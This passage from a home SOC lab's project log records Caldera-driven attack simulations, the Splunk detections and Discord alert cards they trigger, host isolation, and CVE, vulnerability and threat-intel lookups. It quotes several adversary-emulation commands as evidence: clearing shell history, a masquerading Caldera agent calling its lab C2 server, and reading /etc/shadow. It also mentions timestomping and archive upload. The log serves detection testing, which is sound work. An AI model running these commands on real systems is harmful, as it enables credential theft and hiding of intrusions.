**End-to-end proof.** The Masquerading detection fires when the Caldera agent starts, but its 30-minute throttle was still active. The Discovery detection needs three different techniques inside ten minutes, and the Caldera Discovery run only looped `ps`. So `whoami`, `id`, `uname -a`, `hostname` and `ip a` were run by hand on the victim. The next 5-minute search found them, and the **Discovery burst** card appeared in `#soc-alerts` about a minute later: Caldera / manual commands, auditd, Filebeat, Logstash, Splunk alert, custom action, bot, Discord. Times: Splunk and the VMs are UTC, the host PC is UTC+1.

Notes: a second Acknowledge on the same alert produces a harmless 409 in the bot log; and `grep -a` is needed on audit logs because they can contain binary bytes.

## 19. A Caldera-driven alert and a demo run

A full run from a cold start, done for a demo, showed what a restart of the lab really needs:

- **Clocks.** `soc-victim` and `soc-attacker` had been resumed from saved states. The victim still showed 2 November, so its events were stamped two days in the past and Splunk's 15-minute searches found nothing. `timedatectl` said *synchronized: yes* because the host-only network has no NTP server. A cold boot fixed it. Every VM needs a `date -u` check, not only `soc-siem`.
- **The old bot came back.** The bot that was running when `soc-siem` was saved resumed with it, so starting a second copy failed with *address already in use*.
- **The agent in the background.** Pasted into an SSH window, the Sandcat agent stops with the window. Starting it with `nohup` from the home folder keeps it alive. Two agents at once make every operation step run twice.
- **Alert timing.** The Masquerading card (#4) arrived about 5 minutes after the agent started; a later start was silent until the 30-minute throttle ended (card #6). Searches run every 5 minutes and look back 15; with a throttle of 5 minutes, one burst posted three cards (#7 to #9). See [lab-operations.md](lab-operations.md#when-a-card-appears).
- **Caldera drives the Discovery alert.** The built-in Caldera Discovery adversary only repeated `ps` on Linux. A custom ability (`whoami; id; uname -a; hostname; ip a`) in an adversary profile, started as an operation, produced the three techniques by itself and a Discovery card in Discord. Steps in [scenario 02](../attack-scenarios/02-soc-demo-discovery.md).

## 20. Isolation proven from Discord (2026-11-24)

The lab was started from cold with the one-command scripts (Splunk took about 20 minutes to turn healthy, which is normal after a boot), then the last unproven response feature was tested: isolating a host from an incident card.

**Setup on the victim.** The files from [`infra/responder/`](../infra/responder/) were copied over and installed: a `responder` user with a locked password, `soc-isolate`, `soc-unisolate` and `soc-gate` in `/usr/local/sbin`, and a `sudoers.d` entry limited to the two scripts. A dedicated ed25519 key was made on `soc-siem` and added to `/home/responder/.ssh/authorized_keys` with `restrict`, `from="192.168.56.10"` and `command="/usr/local/sbin/soc-gate"`. The bot runs on `soc-siem`, so that is the address the victim sees (the README's old example said `.1`).

**Checks, in order.**

1. From `soc-siem` the key ran `soc-unisolate` (`released`), refused `id` (`denied`) and refused a shell (`denied`, no PTY).
2. `soc-isolate` was run from `soc-siem`. From `soc-attacker`, TCP to the victim's port 22 timed out. From `soc-siem` it still connected. `soc-unisolate` then restored it.
3. The three `RESPONDER_*` settings were added to the bot's `.env` (`RESPONDER_HOSTS=soc-victim=192.168.56.20`, the key path and the known-hosts path) and the bot was restarted.
4. On the real Masquerading card (#100) the Isolate button posted "Isolate completed for soc-victim" with the script output, and the audit channel logged `device.isolate`. `/unisolate host:soc-victim reason:... incident:100` released it, logged as `device.unisolate`.

**What went wrong on the way.**

- Files copied from Windows had CRLF line endings, which made `visudo` report a syntax error at the end of the rule. `sed -i 's/\r$//'` on the victim fixed it. A new `.gitattributes` line forces LF for `responder.sudoers`, and a test fails if any responder file has CRLF.
- Ping still reaches an isolated host, because UFW accepts ICMP echo by default. A ping is therefore not a valid test; use a TCP connection (`nc -zv -w 3 <host> 22`). Closing the ICMP gap is optional. **Closed afterwards:** `soc-isolate` now drops ping from everyone except the SIEM (see `infra/responder/README.md`).
- The `.env` had no `RESPONDER_*` lines at all, so `sed` changed nothing; the lines had to be appended.
- Regenerating the SSH key without updating `authorized_keys` leaves the old key installed. The two must match.
- `/unisolate` requires an incident number, and the host name must match the inventory exactly. `soc-vict` was refused, which is the allow-list doing its job.
- A second Caldera agent appeared on the victim after the isolation test, so every step ran twice. Check `pgrep -a splunkd` shows one line before each operation.

**Heartbeat proven.** Later the same day the pipeline-health alert was tested with a real outage. The cron heartbeat was already installed on the victim (dated 2026-11-18). Filebeat was stopped at 16:50:27 UTC, a few seconds after the last heartbeat was written. The console's pulse widget went silent and card #105, "Heartbeat: no pipeline heartbeat from a host for 15 minutes" (Medium, `soc-victim`), arrived at 17:05 UTC. Starting Filebeat again sent the queued lines and the widget recovered. Note that `grep` on `auth.log` needs `-a`, because the file contains a few non-text bytes and plain `grep` only says "binary file matches".

## 21. First response, fitting buttons, ICMP block and threat-intel keys (2026-11-27)

**In simple words.** After the demo the bot got smarter about what it does on its own, and the lab was re-tested end to end.

- **Automatic first response.** A new High or Medium incident now gets the host hunt, the source-IP hunt and the IP lookup run for it right after the card is posted. The result appears as a second embed, is stored as a comment from `first-response`, and is audited as `auto.first_response`. The bot needed `SPLUNK_URL`, `SPLUNK_VERIFY_TLS` and `SPLUNK_TOKEN` in its `.env` (a read-only Splunk user limited to index `linux`); without them the hunts are skipped and the card says so.
- **Readable commands.** The `exec_cmd` field is only the auditd rule key, so the hunt now builds the real command from the EXECVE fields `a0` to `a5`.
- **Buttons that fit the alert.** Acknowledge is always there, Enrich only when there is a source IP, Isolate only when there is a host and the rule is not a heartbeat.
- **ICMP block.** `soc-isolate` adds a `SOC_ISOLATE` chain at the top of INPUT that drops ping from everyone except the SIEM; `soc-unisolate` removes it. Proven live: attacker ping and `nc` failed while isolated, the SIEM could still ping, and both worked again after `/unisolate`. The chain does not survive a reboot.
- **Threat-intel keys.** AbuseIPDB and VirusTotal keys were added to the bot `.env`. The verdict thresholds were tuned so that one VirusTotal engine no longer makes a clean address Suspicious (`8.8.8.8` now reads Clean).
- **Audit in Splunk.** Both the bot and the console now copy every audit entry to index `soc_audit` through HEC. The code already existed; the bot's `.env` needed `SPLUNK_HEC_URL` and `SPLUNK_HEC_TOKEN` (it already had empty or older copies of both lines, so the new ones were removed to leave one pair), and the console got a third tunnel (18088) and a hidden token prompt. Verified: a Discord `/enrich 8.8.8.8` appeared as `enrich.ip`, and console login, incident list, timeline and Enrich appeared with `channel=web`. A command typed as plain text in Discord, not chosen from the slash-command list, never reaches the bot and leaves no entry.
- **Scheduled re-send.** Queued alerts are now re-sent every two minutes by a Splunk scripted input (`soc_bot_resend.py`), not only when another alert fires. Proven live: a fake alert placed in `local/spool` while the bot was running became a card in `#soc-alerts` within three minutes and the spool emptied. `btool` prints the script path without the slash before the file name; that is only its display and not a fault.
- **Console.** The Enrich tab needs the same two keys in the console's environment, so `scripts/start-console.ps1` now asks for them at hidden prompts.

**What went wrong on the way.**

- The first-response card showed no hunts because the bot `.env` had no Splunk settings.
- Caldera's root-only abilities failed because the agent was not running as root.
- A copy of `soc-isolate` that was never delivered to the victim made the ICMP test fail; the victim has no git, so the script is copied from the PC with `scp`.
- The console lookup said "No threat-intel API keys configured" because only the bot, not the console, had the keys.

## 22. Dress rehearsal (2026-11-30)

**In simple words.** I ran the whole attack from Caldera against the cold-started lab to see what a viewer of the demo would see.

- **The operation.** The adversary *SOC full coverage* ran all six abilities from the victim's agent (running as root) and all six reported success.
- **First wave.** Within about three minutes five cards arrived, each with its ATT&CK tag and an automatic first response: Risky sudo (#140), New local user (#141), Cron job (#142), Discovery burst (#143) and SSH brute force (#144, source `127.0.0.1`, with the Enrich IP button because it carries an address).
- **Two cards seemed missing.** Masquerading and Shell history cleared did not post. The scheduler log showed that Splunk had sent both (`soc_bot_webhook`), but the bot had folded them into the two incidents still open from the cold start (#138 and #139, whose "updated" times matched the alert times). The dashboard heartbeat was not involved: it only displays heartbeats, and the heartbeat alert showed no gap.
- **Getting them fresh.** After closing #138 and #139, waiting out the throttle and restarting the agent, #145 (Shell history cleared) and #146 (Masquerading, source `192.168.56.30`, with Enrich IP and Isolate host, and the first response ending in the source IP verdict, *Internal*) appeared.
- **Isolation from the #146 card.** I clicked Isolate host at 14:36 UTC and released it with `/unisolate` (reason "testing", incident 146) at 14:38 UTC; both audit cards said success. While isolated, the attacker's `ping` to the victim lost 100% of packets and `nc` to port 22 timed out, while the SIEM's `ping` still got all three replies. After the release the attacker's `ping` got 3 of 3 replies and `nc` to port 22 connected.
- **Found on the way.** The first response showed Caldera's hex-encoded `sh -c` commands as hex and the source-IP hunt as raw auditd lines. Both hunts now decode the hex and show the command text. Operating notes are in [lab-operations.md](lab-operations.md) under *When a card appears*.
- **Fresh cards after the fix.** After closing #145 and #146, waiting out the throttle and restarting the agent, Shell history cleared (#147) and Masquerading (#148, source `192.168.56.30`) arrived with readable first responses: the commands on the host (`> $HOME/.bash_history && unset HISTFILE`, `./splunkd -server http://192.168.56.30:8888 -group red`), the events that mention the source IP, and the verdict *Internal*. One cosmetic leftover: arguments that auditd hex-encodes because they contain spaces (such as the SSH test prompts) still show as hex in the host hunt; I left it, because decoding every all-hex argument could mangle real values.

**What went wrong on the way.**

- A second operation does not raise Masquerading again, because the rule matches the agent starting, not the operation.
- Repeat folding looks like a missing card when you test twice inside an hour. Close the old incident first.

## 23. The bot as a service (2026-12-04)

**In simple words.** The bot no longer has to be started by hand in tmux after every boot of `soc-siem`: systemd starts it and brings it back after a crash.

- **What I added.** `infra/systemd/soc-bot-lab.service` runs `python -m soc_bot` as `soc-siem` from `~/SOC_Automation_Bot`, with its `.venv` and `.env`, and restarts it on failure (at most five times in two minutes). `start-siem.sh` and `stop-siem.sh` use the service when it is installed and fall back to tmux otherwise. Install steps are in [lab-operations.md](lab-operations.md); the hardened variant with a separate user and root-only credential files stays in `infra/systemd/` as the next step.
- **Install.** After `daemon-reload` and `enable --now`, the service was `active (running)` and the bot logged in to Discord with its 7 slash commands synced.
- **Boot test.** The VM booted at 11:44:31 and the journal shows the service started at 11:44:59, 28 seconds after boot and before I ran anything by hand, so the bot comes up on its own after a reboot (`journalctl -u soc-bot-lab -b`, compared with `uptime -s`).
- **Cleaning up.** `python -m soc_bot close-stale --older-than 2h` closed the rehearsal incidents (#140 to #150) as benign, with audit entries; `--include-active` is needed for incidents that were acknowledged, such as the old test incidents #1, #2, #4, #16 and #113.
- **Harmless warnings.** The log lines about `PyNaCl` and `davey` only mean Discord voice is not installed; the bot does not use voice.

## 24. CVE lookup (2026-12-04)

- Added a `/cve <id> [incident]` command, a CVE box on the console's Enrich tab and CVE context on first-response cards. Sources: NVD (description, CVSS, CISA exploited-in-the-wild flag) and FIRST EPSS; both are free and need no key (`NVD_API_KEY` is optional and only raises NVD's limit).
- Priority: Known exploited, High, Medium, Low, Unrated, Not found, or Incomplete. A failed source always shows Incomplete, never a reassuring Low, and failures are not cached (results are cached for an hour).
- First responses look up CVE IDs named in the incident's rule, description or hunt rows (up to three) and label them: a CVE named in the evidence does not show that the host is vulnerable.
- Live test (2026-12-04): after `git pull` and `sudo systemctl restart soc-bot-lab` on `soc-siem`, `/cve CVE-2021-44228` in Discord returned priority Known exploited, CVSS 3.1 10.0 CRITICAL, EPSS at the top of the scale, listed by CISA since 2021-12-10 (fix due 2021-12-24), with the footer saying it does not show that any host is vulnerable. `soc-siem` reaches NVD and FIRST without a key. The console box and a first-response card with a CVE in the rule are still to be tried.

## 25. Vulnerability scans (2026-12-04)

- Trivy runs nightly on `soc-victim` (`infra/vuln/soc-vuln-scan`, cron 03:15, OS packages only, 30 minute timeout). Ubuntu 24.04.5 lists 22,648 CVEs, of which only 904 have a fix, so only the fixable ones are shipped as events; one summary event per scan keeps the full counts (22,648 total, 904 fixable, 21,744 with no fix yet).
- Path: `findings.ndjson` -> Filebeat (`soc-vulns` input) -> Logstash (sourcetype `trivy:vuln`, index `vulns`) -> Splunk HEC. Two traps on the way: the HEC token must list `vulns` as an allowed index, and the Logstash index must be set with `update`, not `add_field` (that makes an array and Splunk answers "Incorrect index"). Live check: 906 events (904 findings plus the summary, twice after two scans).
- `/vulns <host> [incident]` reads the latest scan of the host (READ tier, audited as `vulns.lookup`, recorded on the incident if one is given). High-severity first-response cards gain a "Known vulnerabilities on the host" line, always labelled as context. A failed search shows as Incomplete, never as "nothing found"; a scan older than three days is marked old.
- Each nightly scan adds a full copy of the findings, so searches take the latest scan per host (`eventstats max(scan_epoch)`).
- First live `/vulns soc-victim` answered "Not scanned" although the index held 906 events. Cause: Splunk already extracts the JSON fields for sourcetype `trivy:vuln`, and `| spath` extracts them a second time, so every field held two values (`total: ["22648","22648"]`); `tonumber()` on that returns null and the scan time vanished. Fix: take `mvindex(field,0)` of every field, in the search and again in Python. Lesson: a search that returns rows but one empty field looks the same as no data, so check the raw rows (`| table _raw`, `stats count by type`) before blaming permissions.
- Live result (2026-12-04): High fixes pending, 22,648 CVEs listed, 904 with a fix (125 high, 427 medium, 352 low), 21,744 with none yet. A kernel CVE is listed once per kernel package, so the card and the console page now group by CVE (one line per CVE with `+N more` packages).
- The web console has a Vulnerabilities page (host box, facts and a table of fixable CVEs) next to Enrich.
- `soc-siem` is scanned too (2026-12-07). It has no Filebeat, so Logstash tails the scan file through a read-only mount and a `logstash-data` volume that keeps its read position; the event host is taken from the scan line, because the file input would otherwise name the container. The job runs at 04:45 at the lowest CPU and disk priority. First scan by hand: 33,531 CVEs listed, 3,703 with a fix, 29,828 without, with 5.4 GB of memory still available and nothing in swap. That is four times the victim's fixable count, which is what an SIEM VM that has not been updated for a while looks like. `soc-attacker` is deliberately not scanned.
- The first lookup kept at most 1,000 findings, which was enough for the victim (904) but would have cut the SIEM's 3,703 and skewed the severity split towards high. The cap is now 5,000, and a list that is still cut says so on the card and on the page.
- Before and after patching `soc-siem` (2026-12-07): `apt update && apt upgrade` applied every available fix, then the VM was rebooted onto the new kernel (`apt autoremove --purge` was run too, but it found no old kernels to remove). A rescan went from 33,531 CVEs listed with 3,703 fixable to 29,828 listed with 0 fixable (420 critical, 5,292 high, 13,299 medium, 10,817 low, all with no vendor fix yet); the difference is exactly the 3,703 fixes. The card went from "High fixes pending" to "No fixable CVEs". Clearing Trivy's database (`trivy clean --vuln-db`) and rescanning twice gave the same numbers, which ruled out a bad database.
- Bug found by that scan: a scan with nothing fixable writes only a summary line, but the findings search chose the newest scan among finding lines only, so the card showed the older scan's findings (667 CVEs, "Critical fixes pending") beside the new summary. The search now picks the newest scan from all lines, summary included, and only then keeps the findings. Lesson: both searches must agree on which scan they describe.
- Pressing Ctrl+C during the first scan cancels Trivy's database download and prints `FATAL ... context canceled`; that is the interruption, not a failure. The first run takes a few minutes and prints nothing until the end.

## 26. Console restyle (2026-12-14)

- Restyled the web console from a screen recording of a professional dashboard, keeping the layout and the space theme: darker palette, a thin icon rail on the left, a top bar with status chips, an overall status pill and a UTC clock, denser cards with depth and glow, entrance animations and a pointer spotlight. Two rounds of changes, then many small ones asked for while looking at it live.
- New dashboard cards (the user's picks): alerts per hour over 24 hours, open incidents by severity (donut), where incidents stand, vulnerabilities with the share that has a fix, top ATT&CK techniques in the newest alerts, host health from the heartbeat, and (admins) a recent-activity feed from the audit log. The Splunk-backed ones use background probes (`VulnOverviewProbe` next to the existing status and heartbeat probes), so a slow Splunk never slows a page. New modules: `widgets.py`, `overview.py`, `mood.py`, and `static/fx.js`; 18 new tests.
- The assistant button became a small animated robot with seven moods that follow the open incidents and the systems (chill, curious, focused, alarm, panic, offline, think), worked out on the server. Design path: a circle, then a free-standing head, then a body; a drawing in the style of a well-known film robot was declined (not drawing known characters), so the final design is original: boxy head with animated eyes, glass body with a glowing core, floating hands. A round head with the round body, and arms attached to the body, were tried and rejected on looks.
- The chat card and the heartbeat panel were restyled to match (frosted glass, glowing edge, small-caps labels, a compact floating card instead of a full-height panel).
- Constraints kept: no inline script or style, no outside assets, the policy unchanged except that signed-in pages now load three scripts of the site's own (`chat.js`, `heartbeat.js`, `fx.js`).
- Problems met: a glow filter on the head image drew a square box in Edge, so the glow is a gradient layer instead; an old stylesheet rule shifted a pseudo-element, and an antenna overlay drifted when the head tilted, so it was removed. Flask caches templates, so after a template change the console must be restarted, plus Ctrl+Shift+R.
- A real bug found by CI on the pull request: the new top bar set a template variable (`pages`) that the Audit page also uses for its page count, so `/audit` returned a 500. Renamed to `page_names`. Four older tests that matched the previous markup (status strip, script count, border colour, loading-animation slice) were updated. Merged as PR #61; the chat and heartbeat restyle followed as `panels-restyle`.

## 27. OpenCTI threat intel (2026-12-14 and 2026-12-15)

- Built a fourth VM, `soc-cti` (Ubuntu 24.04, 192.168.56.40, 10 GB RAM), for OpenCTI: Docker, `vm.max_map_count` raised, a lean compose stack (Redis, Elasticsearch with a 2 GB heap, MinIO, RabbitMQ, the platform, two workers) and the MITRE ATT&CK connector (about 26,000 bundles). Snapshot "clean base" taken first. Secrets are generated into `~/opencti/.env` on that VM only. Details in [opencti.md](opencti.md).
- Problems met: Docker Hub reset the image pulls (fixed by limiting parallel downloads and retrying); the MITRE connector showed "User is not a service account" until `CONNECTOR_AUTO_CREATE_SERVICE_ACCOUNT=true` was set.
- Bot side: `/intel <value> [incident]` in Discord, a Threat intel box on the console's Enrich page, an OpenCTI GraphQL client with a 10-minute cache, a mock for mock mode, input validation, and `OPENCTI_URL` / `OPENCTI_TOKEN` (both or neither). A failed lookup is Incomplete, never No match, and failures are not cached. The console takes the token at a hidden prompt in `start-console.ps1`. Merged as PR #64 (CI green, including the first run of the Discord tests).
- A least-privilege account: role `soc-bot-readonly` (Access knowledge and Allow token usage only), group `soc-bot` limited to TLP:GREEN and TLP:CLEAR, and a service-account user `soc-bot` with one token.
- Live test (2026-12-15): `198.51.100.7` gave No match; a test observable `203.0.113.9` (score 80, label `test`) gave Likely malicious with its score and label; the observable was deleted afterwards.
- Lessons: a valid token is answered with "You must be logged in" until the role has **Allow token usage**; this OpenCTI issues long tokens starting `flgrn_octi_tkn_`, so a 36-character check is wrong; an observable marked PAP:CLEAR stayed invisible to the account while admin saw it (PAP and TLP are different families), which proved the marking limit works.
- A rate-limit bug on the way: the redesigned dashboard makes up to four calls to the bot's read-only API per page load, and the bot allows 30 a minute, so quick refreshes returned 429, shown as a 502 page. The console's remote client now caches identical reads for 10 seconds (successes only, never errors); merged as PR #63. The Splunk chip showing "unreachable" at the same time was a stale tunnel and cleared by itself.

## 28. Demo mode: one button for the whole demo (2026-12-15 and 2026-12-16)

- Built a Demo page in the web console (pull requests #66, #67 and #68). It is off unless the console starts with `SOC_WEB_DEMO=true`, ADMIN only, loopback only, with a confirmation box, audit entries and one run per ten-minute slot. Four buttons: start the lab and run everything, run all six attacks, run the recon attack only, run the fixed commands. The page shows eight stages, each with an explanation, and lists every incident the run raised.
- How it reaches the VMs: one SSH key on the PC, authorised on all three VMs with a forced command (`/usr/local/sbin/soc-demo-run`) that answers a few fixed words only, plus a narrow sudoers file on each VM (`infra/demo/sudoers/`). Nothing typed in the browser is ever sent to a machine. The console keeps the keys in process memory from hidden prompts; there is no `.env` on the PC.
- Caldera: the console starts a fresh agent as `mus` every run and an operation through the REST API (`SOC demo discovery` or `SOC full coverage`). The new-user ability now uses `sudo useradd` and `sudo userdel`, so the agent does not need root; the victim's sudoers file grants those two commands and `/bin/sh -c true` (for the sudo alert), argument for argument.
- Live result (2026-12-16): one press of the button produced seven incidents (#200 to #206): Discovery burst, shell history, new local user, cron, masquerading (the agent's start), SSH brute force and risky sudo.
- Problems met: Caldera with `--insecure` reads `conf/default.yml`, not `local.yml`, and stores its API keys hashed, so the old key could not be read back (a new random key was written to `default.yml`); a `--fresh` start deletes the loaded profiles (run `attack-scenarios/caldera/install.sh` afterwards, then restart without `--fresh`); a sudoers file that was never installed on the victim made the new-user and sudo attacks fail silently; a start-up that reset the throttle to 30 minutes hid later runs (the start-up now sets 15); the bot's repeat folding (`WEBHOOK_DEDUP_SECONDS`) hid repeat runs behind an old incident number.
- Discord order: alerts and first-response cards used to arrive mixed. The bot now posts one alert at a time, each followed by its own first response, and skips a follow-up that takes more than 90 seconds.
- CI found a flaky test (the audit log was counted before the login entry was written, failing on Python 3.12 only); it now waits for the entry.
- Setup and troubleshooting: [demo-mode.md](demo-mode.md).

## 29. The Splunk trial ran out, and two Caldera lessons (2026-12-22)

- **What happened.** A demo run produced no cards. The console showed "No heartbeat in the last six hours" and the Demo page "0 of 5 commands seen". Everything upstream was healthy (auditd and Filebeat active, clocks in step, the heartbeat cron writing every five minutes), but Filebeat logged `connection reset by peer` to Logstash every five minutes. A Splunk search then failed with "Your Splunk license expired or you have exceeded your license limit too many times", and the Licensing page showed the **60-day Enterprise trial had ended on 20 December 2026**. Splunk had stopped searching and indexing, so nothing could fire an alert.
- **The lesson.** A silent pipeline is not always a broken pipeline. The order that found it: check each hop from the source (services, clocks, logs), then ask Splunk itself. The trial is 60 days and the licence then drops to Free, which has no alerting, so the lab needs a calendar reminder at about 50 days.
- **The fix, a fresh Splunk (about an hour).** Stopped the stack, removed only the two Splunk volumes (`siem_splunk-var` and `siem_splunk-etc`), started it again and waited for `healthy`. Then, from the files in the repository: created the indexes `linux`, `soc_audit` and `vulns`; allowed all three on the HEC token (default `linux`); copied the `soc_bot_alert` app into the container with its `url` and `secret` files (the secret copied from the bot's `.env` without printing it); installed the 15 saved searches; created a read-only role limited to index `linux`, a user for it and a one-year token for the bot; restarted the bot. The old Splunk data was lost; the bot's incident database was not, because it is separate. The new trial ends about 20 February 2027.
- **A bug in my own installer.** `install_alerts.sh` starts by backing up the live `savedsearches.conf`, which does not exist on a fresh Splunk, so it stopped with an error. It now skips the backup when there is nothing to back up and creates the folder.
- **Caldera strips line breaks from multi-line abilities.** Three of the new alerts (Password file read, Login persistence, Timestomping) did not fire on the first full run. The raw audit line showed why: one `touch` with 11 arguments, such as `/tmp/soc-test-stomptouch`. Caldera had run the ability with its line breaks removed, so the lines were glued together (`sudo cat /etc/shadow > /dev/nullexit 0` never ran `cat`). The six older abilities were single lines, which is why they always worked. All ten new abilities are now one line, with the steps joined by semicolons. Rule: write every Caldera ability as one line.
- **The console gave up too soon.** The 16-step operation takes 15 to 20 minutes (Caldera runs one step at a time), but the Demo page waited seven and reported a failure while Caldera was still working. It now waits up to thirty.
- **Result.** One run on 2026-12-22 produced all 14 incidents (#235 to #248), each with its own card and first response. The CVE card names CVE-2021-44228 with CVSS 10.0 (NVD), EPSS 99.9% and the date it joined the CISA exploited list. The first-response commands box lists the login-banner commands (`run-parts`, `update-motd`) last, so the attacker's commands show first.
- **Coverage.** All ten new techniques are marked Tested, each with the card that proves it: #241 credential hunting, #242 timestomp, #243 SSH key and shell profile persistence (the card carries both tags and counted five writes), #244 shadow read, #246 CVE check, #247 archive, upload and download (the card shows the real `tar` and `curl` commands), #248 log tampering.

## 30. Next

- Put the alert throttle back to its normal value (30 minutes) after demos; the Demo page's lab start-up sets 15 minutes, which is the shortest that does not repeat cards.
- Vulnerabilities page in the web console, and scanning the other VMs; details in [roadmap.md](roadmap.md).
- Richer cards: show the commands and techniques on the Discord card (the Discovery search already returns `what` and `commands`; the bot reads only `host`, `src_ip`, `severity`).
- Connect the whole operation to the existing web UI and relay the Claude Code assistant to it.
- A sturdier Masquerading search: check the real executable path, not the typed name `./splunkd`.
- GitHub Actions for the tests and lint.
- Watch the host's memory: the SIEM crashes and the victim's failed starts point to Windows running out of commit (see section 16). Cap WSL's memory with a `.wslconfig` and keep the page file large.
- Add detection 3 (shell history cleared, T1070.003) and decide whether to tighten the discovery threshold.
- Show a friendly message for a second Acknowledge, and update the card after it.
- Try the `op run` setup with a real 1Password item and the systemd credentials on `soc-siem`.
- Review and merge the `web-app` branch.
- Check Anthropic's terms for always-on Claude Code use before switching on the real AI backend, and decide whether the repository is public or private (some pages still say private).
- Housekeeping: delete old intermediate snapshots to keep the disk chains short. Further ideas are in [roadmap.md](roadmap.md).
- Run `/intel` live from `soc-siem` (put `OPENCTI_URL` and `OPENCTI_TOKEN` in the bot's `.env`, restart `soc-bot-lab`) and add what OpenCTI knows to the first-response card.
- Add the CISA exploited-vulnerabilities connector and AlienVault OTX to OpenCTI (check each connector's settings against its repository; keys only in `~/opencti/.env` on `soc-cti`), and take a snapshot "opencti base" once the MITRE import has finished.
- Close the stale open incidents from 4 to 7 December, which keep the threat level at CRITICAL.
